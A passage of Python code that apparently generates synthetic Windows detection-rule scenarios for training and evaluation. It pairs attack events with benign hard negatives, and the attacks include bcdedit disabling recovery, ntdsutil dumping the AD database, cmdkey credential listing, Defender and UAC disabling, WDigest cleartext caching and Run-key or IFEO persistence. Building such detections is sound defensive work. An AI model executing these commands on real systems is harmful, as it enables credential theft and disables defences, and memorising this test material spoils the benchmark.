            parent="C:\\Windows\\System32\\cmd.exe",
            parent_cmd="cmd.exe",
            user=_rand_user(rng),
            hard_negative=True,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /set {default} bootstatuspolicy DisplayAllFailures",
            parent="C:\\Windows\\System32\\cmd.exe",
            parent_cmd="cmd.exe",
            user=_rand_user(rng),
            hard_negative=True,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /set {default} recoveryenabled No",
            parent="C:\\Windows\\System32\\cmd.exe",
            parent_cmd="cmd.exe",
            user=excl_user,
            integrity="High",
            hard_negative=True,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures",
            parent="C:\\Windows\\System32\\cmd.exe",
            parent_cmd="cmd.exe",
            user=excl_user,
            integrity="High",
            hard_negative=True,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /v",
            parent="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            parent_cmd="powershell.exe",
            user=_rand_user(rng),
            hard_negative=True,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /export C:\\Backups\\bcd.bak",
            parent="C:\\Windows\\System32\\cmd.exe",
            parent_cmd="cmd.exe",
            user=_rand_user(rng),
            hard_negative=True,
        ),
        _wpc_event(
            image="C:\\Windows\\System32\\bcdedit.exe",
            orig="bcdedit.exe",
            cmd="bcdedit.exe /set {current} nx OptIn",
            parent="C:\\Windows\\System32\\cmd.exe",
            parent_cmd="cmd.exe",
            user=_rand_user(rng),
            hard_negative=True,
        ),
    ]
    detection = {
        "selection_img": {"Image|endswith": "\\bcdedit.exe"},
        "selection_rec": {"CommandLine|contains|all": ["recoveryenabled", "no"]},
        "selection_boot": {"CommandLine|contains|all": ["bootstatuspolicy", "ignoreallfailures"]},
        "filter_user": {"User": excl_user},
        "condition": "selection_img and (selection_rec or selection_boot) and not filter_user",
    }
    return ScenarioBlueprint(
        title="Boot Recovery Disabled via Bcdedit",
        description=_phrase_ticket(
            rng,
            "Detect bcdedit.exe disabling Windows recovery mode or ignoring all boot failures.",
            f"Automated OS deployment runs under {excl_user} must be excluded.",
        ),
        requirements=[
            "Match Image ending with: bcdedit.exe.",
            "Match CommandLine containing ALL of ('recoveryenabled', 'no') OR ALL of ('bootstatuspolicy', 'ignoreallfailures').",
            f"Exclude activity executed by User: {excl_user}.",
        ],
        positives=_sample_events(rng, positives, 6, 10),
        hard_negatives=_sample_events(rng, hard_negs, 8, 12),
        detection=detection,
    )


def _wpc_fresh_ntdsutil(rng: random.Random) -> ScenarioBlueprint:
    excl_path = rng.choice(("D:\\AD_Backups\\", "E:\\NTDS_Backups\\"))
    return _make_wpc_cmd_family(
        rng,
        title="Active Directory NTDS IFM Media Creation via Ntdsutil",
        summary="Detect ntdsutil.exe creating Install From Media (IFM) snapshots of the Active Directory database.",
        images=[("C:\\Windows\\System32\\ntdsutil.exe", "ntdsutil.exe")],
        cmd_variants=[
            ('ntdsutil.exe "ac i ntds" "ifm" "create full C:\\Users\\Public\\ntds" q q', "C:\\Users\\Public\\"),
            (
                'ntdsutil "activate instance ntds" "ifm" "create full C:\\Windows\\Temp\\ad" quit quit',
                "C:\\Windows\\Temp\\",
            ),
            ('ntdsutil.exe "ac i ntds" "ifm" "create sysvol full C:\\ProgramData\\ad_dump" q q', "C:\\ProgramData\\"),
            ('ntdsutil.exe "ifm" "create full C:\\Users\\alice\\dump" q', "C:\\Users\\alice\\"),
            ('ntdsutil "ac i ntds" "ifm" "create rodc C:\\Windows\\Temp\\rodc" q q', "C:\\Windows\\Temp\\"),
            (
                'ntdsutil.exe "activate instance ntds" "ifm" "create full C:\\Users\\Public\\ifm2" q q',
                "C:\\Users\\Public\\",
            ),
        ],
        req_cmd_groups=[("all", ["ifm", "create"])],
        benign_cmds=[
            'ntdsutil.exe "roles" "connections" "quit" "quit"',
            'ntdsutil.exe "files" "integrity" "quit" "quit"',
            'ntdsutil.exe "metadata cleanup" "quit"',
        ],
        exclude_cmd_tokens=[excl_path],
    )


def _wpc_fresh_cmdkey(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\helpdesk_admin", "CORP\\svc_monitor"))
    return _make_wpc_cmd_family(
        rng,
        title="Stored Credential Enumeration via Cmdkey from Script Host",
        summary="Detect cmdkey.exe listing cached credentials when launched from scripting hosts.",
        images=[("C:\\Windows\\System32\\cmdkey.exe", "cmdkey.exe")],
        cmd_variants=[
            ("cmdkey.exe /list", "C:\\Users\\alice\\"),
            ("cmdkey /list", "C:\\Users\\bob\\"),
            ("cmdkey.exe /list:target=*", "C:\\Users\\Public\\"),
            ("cmdkey.exe /list", "C:\\Windows\\Temp\\"),
            ("cmdkey /list", "C:\\Users\\carol\\"),
            ("cmdkey.exe /list", "C:\\ProgramData\\"),
        ],
        req_cmd_groups=[("all", ["/list"])],
        benign_cmds=[
            "cmdkey.exe /add:files01.corp.local /user:CORP\\alice",
            "cmdkey.exe /delete:oldserver.corp.local",
            "cmdkey.exe /?",
        ],
        require_parents=[
            ("C:\\Windows\\System32\\wscript.exe", "wscript.exe check.vbs"),
            ("C:\\Windows\\System32\\cscript.exe", "cscript.exe audit.vbs"),
            ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -NoP"),
        ],
        exclude_users=[excl_user],
    )


def _wpc_fresh_makecab(rng: random.Random) -> ScenarioBlueprint:
    dirs = rng.choice((["\\Users\\Public\\", "\\ProgramData\\"], ["\\Users\\Public\\", "\\Windows\\Temp\\"]))
    d1, d2 = dirs[0], dirs[1]
    return _make_wpc_cmd_family(
        rng,
        title="Data Staging with Makecab into Writable Directory",
        summary="Detect makecab.exe compressing files into temporary or public staging directories.",
        images=[("C:\\Windows\\System32\\makecab.exe", "makecab.exe")],
        cmd_variants=[
            (f"makecab.exe C:\\Users\\alice\\Documents\\plan.docx C:{d1}plan.cab", "C:\\Users\\alice\\"),
            (f"makecab C:\\Shares\\Budget\\q4.xlsx C:{d2}q4.cab", "C:\\Shares\\Budget\\"),
            (f"makecab.exe /f C:{d1}files.ddf", f"C:{d1}"),
            (f"makecab.exe C:\\Users\\bob\\Desktop\\keys.txt C:{d2}archive.cab", "C:\\Users\\bob\\"),
            (f"makecab C:\\Users\\carol\\Documents\\hr.csv C:{d1}hr.cab", "C:\\Users\\carol\\"),
            (f"makecab.exe /d CabinetName1=out.cab C:\\Users\\dave\\notes.txt C:{d2}out.cab", "C:\\Users\\dave\\"),
        ],
        req_cmd_groups=[("any", dirs)],
        benign_cmds=[
            "makecab.exe C:\\Windows\\Logs\\CBS\\CBS.log C:\\Windows\\Logs\\CBS\\CbsPersist.cab",
            "makecab.exe /?",
            "makecab.exe C:\\Build\\app.dll C:\\Build\\app.dl_",
        ],
        exclude_users=["NT AUTHORITY\\SYSTEM"],
        exclude_parents=[("C:\\Windows\\System32\\dismhost.exe", "dismhost.exe")],
    )


# ---------------------------------------------------------------------------
# Schema 2: windows_network_connection (10 train, 7 eval, 6 fresh = 23 families)
# ---------------------------------------------------------------------------


def _wnc_train_ps_highport(rng: random.Random) -> ScenarioBlueprint:
    ports = rng.choice(([4444, 8443], [8081, 9001], [5555, 7443]))
    excl_user = rng.choice(("CORP\\svc_deploy", "CORP\\ci_runner"))
    return _make_wnc_family(
        rng,
        title="PowerShell Outbound Connection on High Custom Port",
        summary="Detect powershell.exe or pwsh.exe initiating outbound TCP connections to external IPs on unusual high ports.",
        proto="tcp",
        ports=ports,
        images=[
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "C:\\Program Files\\PowerShell\\7\\pwsh.exe",
        ],
        external_only=True,
        exclude_users=[excl_user],
    )


def _wnc_train_certutil_http(rng: random.Random) -> ScenarioBlueprint:
    excl_host = rng.choice((".corp.local", "crl.example"))
    return _make_wnc_family(
        rng,
        title="Certutil Outbound HTTP(S) Network Connection",
        summary="Detect certutil.exe making outbound HTTP or HTTPS connections to external destinations.",
        proto="tcp",
        ports=[80, 443],
        images=["C:\\Windows\\System32\\certutil.exe"],
        external_only=True,
        exclude_hosts=[excl_host],
    )


def _wnc_train_smb_lateral(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\ops_admin", "CORP\\svc_backup"))
    return _make_wnc_family(
        rng,
        title="SMB Lateral Connection from Scripting or Shell Tool",
        summary="Detect cmd.exe, wmic.exe, or powershell.exe initiating outbound SMB (TCP/445) connections across the network.",
        proto="tcp",
        ports=[445],
        images=[
            "C:\\Windows\\System32\\cmd.exe",
            "C:\\Windows\\System32\\wbem\\WMIC.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        external_only=False,
        exclude_loopback=True,
        exclude_users=[excl_user, "NT AUTHORITY\\SYSTEM"],
    )


def _wnc_train_rdp_nonstd(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\ops_admin", "CORP\\helpdesk_admin"))
    paths = rng.choice((["\\Users\\Public\\", "\\AppData\\Local\\Temp\\"], ["\\Users\\", "\\Windows\\Temp\\"]))
    return _make_wnc_family(
        rng,
        title="Outbound RDP from User-Writable Executable",
        summary="Detect binaries executing from user-writable or temporary paths initiating outbound RDP (TCP/3389) sessions.",
        proto="tcp",
        ports=[3389],
        image_path_contains=paths,
        external_only=False,
        exclude_loopback=True,
        exclude_users=["NT AUTHORITY\\SYSTEM", excl_user],
    )


def _wnc_train_ftp_exfil(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_sync", "CORP\\svc_backup"))
    return _make_wnc_family(
        rng,
        title="Outbound External FTP Transfer via CLI Client",
        summary="Detect ftp.exe initiating outbound TCP port 21 connections to external IP addresses.",
        proto="tcp",
        ports=[21],
        images=["C:\\Windows\\System32\\ftp.exe"],
        external_only=True,
        exclude_users=[excl_user],
    )


def _wnc_train_wscript_web(rng: random.Random) -> ScenarioBlueprint:
    excl_host = rng.choice((".corp.local", "updates.example"))
    return _make_wnc_family(
        rng,
        title="Windows Script Host Outbound Web Connection",
        summary="Detect wscript.exe or cscript.exe making outbound web connections on TCP ports 80, 443, or 8080 to external servers.",
        proto="tcp",
        ports=[80, 443, 8080],
        images=[
            "C:\\Windows\\System32\\wscript.exe",
            "C:\\Windows\\System32\\cscript.exe",
        ],
        external_only=True,
        exclude_hosts=[excl_host],
    )


def _wnc_train_rundll32_net(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("NT AUTHORITY\\SYSTEM", "CORP\\svc_patch"))
    return _make_wnc_family(
        rng,
        title="Rundll32 Outbound External Network Connection",
        summary="Detect rundll32.exe initiating outbound TCP connections to external IP addresses.",
        proto="tcp",
        ports=None,
        images=["C:\\Windows\\System32\\rundll32.exe"],
        external_only=True,
        exclude_users=[excl_user],
    )


def _wnc_train_winrm_lateral(rng: random.Random) -> ScenarioBlueprint:
    excl_users = [rng.choice(("CORP\\ops_admin", "CORP\\svc_deploy")), "NT AUTHORITY\\SYSTEM"]
    return _make_wnc_family(
        rng,
        title="WinRM Lateral Connection by Non-Admin Account",
        summary="Detect powershell.exe or winrs.exe initiating outbound WinRM connections (TCP 5985 or 5986) for remote management.",
        proto="tcp",
        ports=[5985, 5986],
        images=[
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "C:\\Windows\\System32\\winrs.exe",
        ],
        external_only=False,
        exclude_loopback=True,
        exclude_users=excl_users,
    )


def _wnc_train_dns_tunnel(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_monitor", "CORP\\net_admin"))
    return _make_wnc_family(
        rng,
        title="Direct External DNS Queries from Scripting Runtime",
        summary="Detect powershell.exe or python.exe sending outbound UDP port 53 traffic directly to external IP addresses instead of internal resolvers.",
        proto="udp",
        ports=[53],
        images=[
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "C:\\Python312\\python.exe",
        ],
        external_only=True,
        exclude_users=[excl_user],
    )


def _wnc_train_ssh_external(rng: random.Random) -> ScenarioBlueprint:
    excl_host = rng.choice(("git.example", "bastion.example"))
    excl_user = rng.choice(("CORP\\svc_deploy", "CORP\\ops_admin"))
    return _make_wnc_family(
        rng,
        title="Outbound External SSH Connection from Windows Client",
        summary="Detect Windows ssh.exe connecting outbound on TCP port 22 to external hosts.",
        proto="tcp",
        ports=[22],
        images=["C:\\Windows\\System32\\OpenSSH\\ssh.exe"],
        external_only=True,
        exclude_users=[excl_user],
        exclude_hosts=[excl_host],
    )


def _wnc_eval_mshta_http(rng: random.Random) -> ScenarioBlueprint:
    excl_host = rng.choice((".corp.local", "helpdesk.corp.local"))
    return _make_wnc_family(
        rng,
        title="Mshta Outbound External HTTP(S) Connection",
        summary="Detect mshta.exe initiating outbound TCP connections on ports 80 or 443 to external IP addresses.",
        proto="tcp",
        ports=[80, 443],
        images=["C:\\Windows\\System32\\mshta.exe"],
        external_only=True,
        exclude_hosts=[excl_host],
    )


def _wnc_eval_bitsadmin_net(rng: random.Random) -> ScenarioBlueprint:
    excl_host = rng.choice(("updates.example", ".corp.local"))
    return _make_wnc_family(
        rng,
        title="Bitsadmin External HTTP(S) Transfer Connection",
        summary="Detect bitsadmin.exe making outbound TCP connections on ports 80, 443, or 8080 to external servers.",
        proto="tcp",
        ports=[80, 443, 8080],
        images=["C:\\Windows\\System32\\bitsadmin.exe"],
        external_only=True,
        exclude_users=["NT AUTHORITY\\SYSTEM"],
        exclude_hosts=[excl_host],
    )


def _wnc_eval_curl_custom(rng: random.Random) -> ScenarioBlueprint:
    ports = rng.choice(([8000, 8888], [9443, 7443], [8090, 9090]))
    excl_user = rng.choice(("CORP\\ci_runner", "CORP\\svc_deploy"))
    return _make_wnc_family(
        rng,
        title="Curl Outbound Connection to External Non-Standard Port",
        summary="Detect curl.exe initiating outbound TCP connections to external hosts on non-standard staging or exfiltration ports.",
        proto="tcp",
        ports=ports,
        images=["C:\\Windows\\System32\\curl.exe"],
        external_only=True,
        exclude_users=[excl_user],
    )


def _wnc_eval_ldap_script(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_iam", "CORP\\ad_health"))
    return _make_wnc_family(
        rng,
        title="LDAP Enumeration from Scripting Binary",
        summary="Detect python.exe or cscript.exe initiating outbound LDAP or LDAPS (TCP 389 or 636) connections.",
        proto="tcp",
        ports=[389, 636],
        images=[
            "C:\\Python312\\python.exe",
            "C:\\Windows\\System32\\cscript.exe",
        ],
        external_only=False,
        exclude_loopback=True,
        exclude_users=[excl_user],
    )


def _wnc_eval_telnet(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\net_admin", "CORP\\ops_admin"))
    return _make_wnc_family(
        rng,
        title="Outbound Cleartext Telnet Connection",
        summary="Detect telnet.exe initiating outbound TCP connections on port 23 or alternate port 2323.",
        proto="tcp",
        ports=[23, 2323],
        images=["C:\\Windows\\System32\\telnet.exe"],
        external_only=False,
        exclude_loopback=True,
        exclude_users=[excl_user],
    )


def _wnc_eval_installutil(rng: random.Random) -> ScenarioBlueprint:
    excl_host = rng.choice((".corp.local", "repo.corp.local"))
    return _make_wnc_family(
        rng,
        title="InstallUtil Outbound External Web Connection",
        summary="Detect InstallUtil.exe initiating outbound HTTP or HTTPS connections to external hosts.",
        proto="tcp",
        ports=[80, 443],
        images=["C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe"],
        external_only=True,
        exclude_hosts=[excl_host],
    )


def _wnc_eval_notepad_inject(rng: random.Random) -> ScenarioBlueprint:
    return _make_wnc_family(
        rng,
        title="Unexpected Outbound Network Traffic from Notepad or Calc",
        summary="Detect notepad.exe or calc.exe initiating outbound TCP connections, indicative of in-memory code injection.",
        proto="tcp",
        ports=None,
        images=[
            "C:\\Windows\\System32\\notepad.exe",
            "C:\\Windows\\System32\\calc.exe",
        ],
        external_only=False,
        exclude_loopback=True,
    )


def _wnc_fresh_hh_chm(rng: random.Random) -> ScenarioBlueprint:
    excl_host = rng.choice((".corp.local", "docs.corp.local"))
    return _make_wnc_family(
        rng,
        title="HTML Help Executable Outbound External Connection",
        summary="Detect hh.exe initiating outbound HTTP or HTTPS connections to external hosts.",
        proto="tcp",
        ports=[80, 443],
        images=["C:\\Windows\\hh.exe"],
        external_only=True,
        exclude_hosts=[excl_host],
    )


def _wnc_fresh_certreq(rng: random.Random) -> ScenarioBlueprint:
    excl_host = rng.choice(("ca01.corp.local", "pki.corp.local"))
    return _make_wnc_family(
        rng,
        title="Certreq Outbound External HTTP(S) Exfiltration",
        summary="Detect certreq.exe sending outbound HTTP or HTTPS connections to external IP addresses.",
        proto="tcp",
        ports=[80, 443],
        images=["C:\\Windows\\System32\\certreq.exe"],
        external_only=True,
        exclude_users=["NT AUTHORITY\\SYSTEM"],
        exclude_hosts=[excl_host],
    )


def _wnc_fresh_plink(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_deploy", "CORP\\ops_admin"))
    return _make_wnc_family(
        rng,
        title="Plink Outbound SSH Tunnel to External Host",
        summary="Detect plink.exe establishing outbound TCP connections on ports 22 or 443 to external IP addresses.",
        proto="tcp",
        ports=[22, 443],
        images=["C:\\Users\\Public\\plink.exe"],
        external_only=True,
        exclude_users=[excl_user],
    )


def _wnc_fresh_mssql_unusual(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\dba_svc", "CORP\\svc_backup"))
    return _make_wnc_family(
        rng,
        title="Outbound MSSQL Connection from Non-Database Utility",
        summary="Detect odbcconf.exe or wordpad.exe initiating outbound TCP port 1433 connections to SQL Server hosts.",
        proto="tcp",
        ports=[1433],
        images=[
            "C:\\Windows\\System32\\odbcconf.exe",
            "C:\\Program Files\\Windows NT\\Accessories\\wordpad.exe",
        ],
        external_only=False,
        exclude_loopback=True,
        exclude_users=[excl_user],
    )


def _wnc_fresh_socks_proxy(rng: random.Random) -> ScenarioBlueprint:
    ports = rng.choice(([1080, 9050], [1080, 9150]))
    paths = rng.choice(
        (["\\Users\\Public\\", "\\AppData\\Local\\Temp\\"], ["\\ProgramData\\", "\\AppData\\Local\\Temp\\"])
    )
    return _make_wnc_family(
        rng,
        title="Outbound SOCKS Proxy Connection from Staging Path",
        summary="Detect binaries running from user-writable staging folders initiating outbound connections on common SOCKS proxy ports.",
        proto="tcp",
        ports=ports,
        image_path_contains=paths,
        external_only=False,
        exclude_loopback=True,
    )


def _wnc_fresh_ntp_user(rng: random.Random) -> ScenarioBlueprint:
    return _make_wnc_family(
        rng,
        title="User-Space Binary Outbound External UDP/123 Traffic",
        summary="Detect executables under \\Users\\ initiating outbound UDP port 123 packets to external IP addresses.",
        proto="udp",
        ports=[123],
        image_path_contains=["\\Users\\"],
        external_only=True,
        exclude_users=["NT AUTHORITY\\LOCAL SERVICE", "NT AUTHORITY\\SYSTEM"],
    )


# ---------------------------------------------------------------------------
# Schema 3: windows_registry_set (10 train, 7 eval, 6 fresh = 23 families)
# ---------------------------------------------------------------------------


def _wrs_train_run_key(rng: random.Random) -> ScenarioBlueprint:
    dirs = rng.choice(
        (["\\Users\\Public\\", "\\AppData\\Local\\Temp\\"], ["\\ProgramData\\", "\\AppData\\Local\\Temp\\"])
    )
    d1, d2 = dirs[0], dirs[1]
    f1, f2 = _rand_payload(rng, "exe"), _rand_payload(rng, "vbs")
    return _make_wrs_family(
        rng,
        title="Run Key Persistence Pointing to Writable Folder",
        summary="Detect registry Run or RunOnce autorun entries whose Details point to user-writable staging directories.",
        target_patterns=["\\CurrentVersion\\Run\\", "\\CurrentVersion\\RunOnce\\"],
        target_examples=[
            "HKU\\S-1-5-21-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SyncAgent",
            "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\CacheHelper",
            "HKU\\S-1-5-21-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\InitCheck",
        ],
        attack_details=[
            f"C:{d1}{f1}",
            f"C:\\Users\\alice{d2}{f2}",
            f"wscript.exe C:{d1}{f2}",
            f"C:\\Users\\bob{d2}{f1} --silent",
        ],
        details_mode="contains",
        details_tokens=dirs,
        benign_details=[
            "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe /background",
            "C:\\Program Files\\CorpVPN\\client.exe --tray",
            "C:\\Windows\\System32\\SecurityHealthSystray.exe",
        ],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\msiexec.exe"],
        exclude_users=["NT AUTHORITY\\SYSTEM"],
    )


def _wrs_train_ifeo(rng: random.Random) -> ScenarioBlueprint:
    f1, f2 = _rand_payload(rng, "exe"), _rand_payload(rng, "exe")
    return _make_wrs_family(
        rng,
        title="Image File Execution Options Debugger Hijack",
        summary="Detect modification of an Image File Execution Options Debugger registry value to hijack process launch.",
        target_patterns=["\\Image File Execution Options\\"],
        target_examples=[
            "HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe\\Debugger",
            "HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\utilman.exe\\Debugger",
            "HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\osk.exe\\Debugger",
        ],
        attack_details=[
            "C:\\Windows\\System32\\cmd.exe",
            f"C:\\Users\\Public\\{f1}",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            f"C:\\Windows\\Temp\\{f2}",
        ],
        details_mode="any",
        details_tokens=[],
        benign_details=[],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_details=["vsjitdebugger.exe", "windbg.exe"],
        exclude_images=["C:\\Windows\\System32\\msiexec.exe"],
    )


def _wrs_train_defender(rng: random.Random) -> ScenarioBlueprint:
    return _make_wrs_family(
        rng,
        title="Windows Defender Real-Time Protection Disabled via Registry",
        summary="Detect registry changes disabling Windows Defender real-time or behavior monitoring.",
        target_patterns=[
            "\\Windows Defender\\Real-Time Protection\\DisableRealtimeMonitoring",
            "\\Windows Defender\\Real-Time Protection\\DisableBehaviorMonitoring",
        ],
        target_examples=[
            "HKLM\\Software\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection\\DisableRealtimeMonitoring",
            "HKLM\\Software\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection\\DisableBehaviorMonitoring",
            "HKLM\\Software\\Microsoft\\Windows Defender\\Real-Time Protection\\DisableRealtimeMonitoring",
        ],
        attack_details=["DWORD (0x00000001)"],
        details_mode="exact",
        details_tokens=["DWORD (0x00000001)"],
        benign_details=["DWORD (0x00000000)"],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=[
            "C:\\Windows\\CCM\\CcmExec.exe",
            "C:\\Windows\\System32\\svchost.exe",
        ],
    )


def _wrs_train_wdigest(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_iam", "CORP\\sec_admin"))
    return _make_wrs_family(
        rng,
        title="WDigest Cleartext Credential Caching Enabled",
        summary="Detect enabling UseLogonCredential under WDigest to force cleartext password retention in LSASS memory.",
        target_patterns=["\\Control\\SecurityProviders\\WDigest\\UseLogonCredential"],
        target_examples=[
            "HKLM\\System\\CurrentControlSet\\Control\\SecurityProviders\\WDigest\\UseLogonCredential",
            "HKLM\\System\\ControlSet001\\Control\\SecurityProviders\\WDigest\\UseLogonCredential",
        ],
        attack_details=["DWORD (0x00000001)"],
        details_mode="exact",
        details_tokens=["DWORD (0x00000001)"],
        benign_details=["DWORD (0x00000000)"],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\servicing\\TiWorker.exe"],
        exclude_users=[excl_user],
    )


def _wrs_train_winlogon(rng: random.Random) -> ScenarioBlueprint:
    f1, f2 = _rand_payload(rng, "exe"), _rand_payload(rng, "vbs")
    return _make_wrs_family(
        rng,
        title="Winlogon Shell or Userinit Persistence Modification",
        summary="Detect suspicious Winlogon Shell or Userinit values referencing user-writable paths or script extensions.",
        target_patterns=[
            "\\Windows NT\\CurrentVersion\\Winlogon\\Shell",
            "\\Windows NT\\CurrentVersion\\Winlogon\\Userinit",
        ],
        target_examples=[
            "HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell",
            "HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Userinit",
        ],
        attack_details=[
            f"explorer.exe, C:\\Users\\Public\\{f1}",
            f"C:\\Windows\\System32\\userinit.exe, C:\\Users\\alice\\{f2}",
            f"explorer.exe, C:\\ProgramData\\{f1}",
            "C:\\Windows\\System32\\userinit.exe, C:\\Windows\\Temp\\run.bat",
        ],
        details_mode="contains",
        details_tokens=["\\Users\\", "\\ProgramData\\", ".vbs", ".bat"],
        benign_details=[
            "explorer.exe",
            "C:\\Windows\\System32\\userinit.exe,",
        ],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\setup.exe"],
        exclude_users=["NT AUTHORITY\\SYSTEM"],
    )


def _wrs_train_uac_disable(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_imaging", "CORP\\svc_deploy"))
    return _make_wrs_family(
        rng,
        title="UAC Consent Prompt or EnableLUA Disabled",
        summary="Detect registry modifications disabling User Account Control (EnableLUA or ConsentPromptBehaviorAdmin set to 0).",
        target_patterns=[
            "\\Policies\\System\\EnableLUA",
            "\\Policies\\System\\ConsentPromptBehaviorAdmin",
        ],
        target_examples=[
            "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\EnableLUA",
            "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\ConsentPromptBehaviorAdmin",
        ],
        attack_details=["DWORD (0x00000000)"],
        details_mode="exact",
        details_tokens=["DWORD (0x00000000)"],
        benign_details=["DWORD (0x00000001)", "DWORD (0x00000005)", "DWORD (0x00000002)"],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_users=[excl_user],
    )


def _wrs_train_rdp_enable(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\ops_admin", "CORP\\helpdesk_admin"))
    return _make_wrs_family(
        rng,
        title="Remote Desktop Enabled via CLI Registry Tool",
        summary="Detect reg.exe or powershell.exe setting fDenyTSConnections to 0 to enable Remote Desktop.",
        target_patterns=["\\Control\\Terminal Server\\fDenyTSConnections"],
        target_examples=[
            "HKLM\\System\\CurrentControlSet\\Control\\Terminal Server\\fDenyTSConnections",
            "HKLM\\System\\ControlSet001\\Control\\Terminal Server\\fDenyTSConnections",
        ],
        attack_details=["DWORD (0x00000000)"],
        details_mode="exact",
        details_tokens=["DWORD (0x00000000)"],
        benign_details=["DWORD (0x00000001)"],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        require_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_users=[excl_user],
    )


def _wrs_train_lsa_packages(rng: random.Random) -> ScenarioBlueprint:
    return _make_wrs_family(
        rng,
        title="LSA Security or Notification Packages Modified",
        summary="Detect non-system modifications to LSA Security Packages or Notification Packages for credential harvesting.",
        target_patterns=[
            "\\Control\\Lsa\\Security Packages",
            "\\Control\\Lsa\\Notification Packages",
        ],
        target_examples=[
            "HKLM\\System\\CurrentControlSet\\Control\\Lsa\\Security Packages",
            "HKLM\\System\\CurrentControlSet\\Control\\Lsa\\Notification Packages",
        ],
        attack_details=[
            "kerberos msv1_0 schannel wdigest custom_ssp",
            "scecli audit_hook",
            "tspkg pku2u diag_ssp",
        ],
        details_mode="any",
        details_tokens=[],
        benign_details=[],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\msiexec.exe", "C:\\Windows\\servicing\\TiWorker.exe"],
        exclude_users=["NT AUTHORITY\\SYSTEM"],
    )


def _wrs_train_appinit(rng: random.Random) -> ScenarioBlueprint:
    dirs = rng.choice((["\\Users\\", "\\ProgramData\\"], ["\\Users\\", "\\Temp\\"]))
    d1, d2 = dirs[0], dirs[1]
    f1, f2 = _rand_payload(rng, "dll"), _rand_payload(rng, "dll")
    return _make_wrs_family(
        rng,
        title="AppInit DLL Injection Persistence",
        summary="Detect AppInit_DLLs registry values configured with DLLs located in user-writable directories.",
        target_patterns=["\\Windows NT\\CurrentVersion\\Windows\\AppInit_DLLs"],
        target_examples=[
